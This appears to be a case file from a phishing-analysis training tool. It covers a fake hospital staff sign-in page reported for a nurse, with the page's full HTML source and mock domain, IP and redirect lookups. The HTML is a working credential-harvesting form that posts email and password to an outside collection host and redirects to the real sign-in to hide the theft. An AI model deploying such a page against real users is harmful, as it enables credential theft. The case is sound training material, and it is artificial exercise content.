import type { PhishCase } from "../types";

const PAGE = "http://203.0.113.55/medcore/staff/login.php?u=n.smits%40medcorehealth.org&ref=roster";
const ACTION = "http://formrelay-sync.xyz/collect.php?src=mc";
const RESET = "http://203.0.113.55/medcore/staff/reset.php";
const PRIVACY = "http://203.0.113.55/medcore/staff/privacy.html";

export const case_: PhishCase = {
  id: "staff-portal-login",
  title: "Staff portal page",
  channel: "web",
  level: "beginner",
  company: "medcore",
  brief:
    "Check Point raised an alert at 09:15 for n.smits (Clinical Nurse) on WS-NURS-033. The page she opened was captured in the analysis browser. " +
    "Review it, decide what happened, flag what supports your decision and choose the response.",
  artifact: {
    kind: "web",
    url: PAGE,
    urlSpot: "s1",
    secure: false,
    tabTitle: "MedCore Staff Portal - Sign in",
    favicon: "M",
    arrivedFrom:
      "Check Point URL Filtering on the MedCore gateway: n.smits on WS-NURS-033 (192.168.10.33) opened this page at 09:14 (category Uncategorized, action Accept), " +
      "referred from Outlook on the web, then sent an HTTP POST to formrelay-sync.xyz at 09:15.",
    body: [
      { t: "logo", spot: "s2", brand: "MedCore", color: "#0f766e", sub: "Staff Portal" },
      { t: "banner", spot: "s3", tone: "info", text: "Your session has expired. Please sign in again to open the shared document." },
      { t: "h", inl: [{ t: "spot", spot: "s4", text: "Sign in to continue" }] },
      { t: "p", inl: [{ t: "spot", spot: "s5", text: "December shift roster (Cardiology) was shared with you by the Planning Office." }] },
      {
        t: "form", spot: "s7", action: ACTION, submit: "Sign in",
        fields: [
          { label: "Email address", type: "email", value: "n.smits@medcorehealth.org", spot: "s8" },
          { label: "Password", type: "password", spot: "s9" },
        ],
      },
      { t: "p", inl: [{ t: "link", spot: "s10", text: "Forgot your password?", href: RESET }] },
      { t: "small", inl: [{ t: "spot", spot: "s11", text: "For help, contact the ICT Service Desk on ext. 2200." }] },
      { t: "hr" },
      { t: "small", inl: [
        { t: "spot", spot: "s12", text: "© 2025 MedCore Regional Hospital. All rights reserved." },
        " ",
        { t: "link", spot: "s13", text: "Privacy", href: PRIVACY },
      ] },
    ],
    source: `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>MedCore Staff Portal - Sign in</title>
<link rel="stylesheet" href="assets/portal.css">
<link rel="icon" href="assets/favicon.png">
</head>
<body>
<div class="card">
  <img src="assets/medcore-logo.png" alt="MedCore" class="logo">
  <div class="notice">Your session has expired. Please sign in again to open the shared document.</div>
  <h1>Sign in to continue</h1>
  <p>December shift roster (Cardiology) was shared with you by the Planning Office.</p>
  <form method="POST" action="http://formrelay-sync.xyz/collect.php?src=mc" id="f">
    <label>Email address</label>
    <input type="email" name="login" value="n.smits@medcorehealth.org">
    <label>Password</label>
    <input type="password" name="passwd" autocomplete="off">
    <input type="hidden" name="ua" id="ua">
    <input type="hidden" name="ref" value="roster">
    <button type="submit">Sign in</button>
  </form>
  <p><a href="reset.php">Forgot your password?</a></p>
  <p class="small">For help, contact the ICT Service Desk on ext. 2200.</p>
  <hr>
  <p class="small">&copy; 2025 MedCore Regional Hospital. All rights reserved. <a href="privacy.html">Privacy</a></p>
</div>
<script>
  document.getElementById('ua').value = navigator.userAgent;
</script>
</body>
</html>`,
  },
  tools: {
    urls: [
      {
        url: PAGE,
        finalUrl: PAGE,
        finalTitle: "MedCore Staff Portal - Sign in",
        screenshotNote: "The same page as captured: a MedCore-branded sign-in card served over plain HTTP from a bare IP address. The browser shows 'Not secure'.",
      },
      {
        url: ACTION,
        redirects: [
          { url: ACTION, status: 302 },
          { url: "https://sso.medcorehealth.org/", status: 200 },
        ],
        finalUrl: "https://sso.medcorehealth.org/",
        finalTitle: "MedCore Single Sign-On",
        screenshotNote:
          "A POST with dummy values is accepted and answered with 302 to the real MedCore single sign-on page, so a victim thinks the first attempt simply failed and signs in again on the real site.",
      },
      {
        url: RESET,
        finalUrl: RESET,
        finalTitle: "404 Not Found",
        screenshotNote: "nginx 404 page: the link is decoration, there is no password reset on this host.",
      },
      {
        url: PRIVACY,
        finalUrl: PRIVACY,
        finalTitle: "404 Not Found",
        screenshotNote: "nginx 404 page.",
      },
    ],
    domains: [
      {
        domain: "formrelay-sync.xyz",
        registered: "2026-12-03",
        registrar: "NameCheap, Inc.",
        registrant: "REDACTED FOR PRIVACY",
        nameServers: ["dns1.registrar-servers.com", "dns2.registrar-servers.com"],
        a: ["203.0.113.56"],
        asn: "AS64514 (Strovia Cloud SRL, RO)",
        reputation: [
          { engine: "Arclight", verdict: "suspicious", note: "Newly registered, receives cross-site form posts" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "malicious", note: "Credential collection endpoint" },
          { engine: "Bastion", verdict: "unrated" },
        ],
        categories: ["Newly registered domain"],
        firstSeen: "2026-12-04",
      },
      {
        domain: "medcorehealth.org",
        registered: "2003-05-20",
        registrar: "MarkMonitor Inc.",
        registrant: "MedCore Regional Hospital",
        nameServers: ["ns1-07.azure-dns.com", "ns2-07.azure-dns.net"],
        mx: ["0 medcorehealth-org.mail.protection.outlook.com"],
        spf: "v=spf1 include:spf.protection.outlook.com -all",
        dmarc: "v=DMARC1; p=reject; pct=100; rua=mailto:dmarc-reports@medcorehealth.org",
        reputation: [
          { engine: "Arclight", verdict: "clean" },
          { engine: "Vigilo", verdict: "clean" },
          { engine: "Northwatch", verdict: "clean" },
          { engine: "Kestrel", verdict: "clean" },
          { engine: "Bastion", verdict: "clean" },
        ],
        categories: ["Health"],
        cert: {
          issuer: "DigiCert Global G2 TLS RSA SHA256 2020 CA1",
          subject: "CN=sso.medcorehealth.org",
          san: ["sso.medcorehealth.org"],
          notBefore: "2026-06-02T00:00:00Z",
          notAfter: "2027-06-01T23:59:59Z",
        },
      },
    ],
    ips: [
      {
        ip: "203.0.113.55",
        asn: "AS64514 (Strovia Cloud SRL)",
        country: "Romania",
        rdns: "vps55.strovia-cloud.net",
        reputation: [
          { engine: "Arclight", verdict: "malicious", note: "Serves pages imitating hospital staff portals" },
          { engine: "Vigilo", verdict: "suspicious" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "malicious" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
      {
        ip: "203.0.113.56",
        asn: "AS64514 (Strovia Cloud SRL)",
        country: "Romania",
        reputation: [
          { engine: "Arclight", verdict: "unrated" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "malicious", note: "Receives harvested credentials" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
    ],
  },
  skills: ["Reading the address bar", "Plain HTTP and raw IP addresses", "Where a form really posts", "Pre-filled victim addresses", "When to reset credentials"],
};
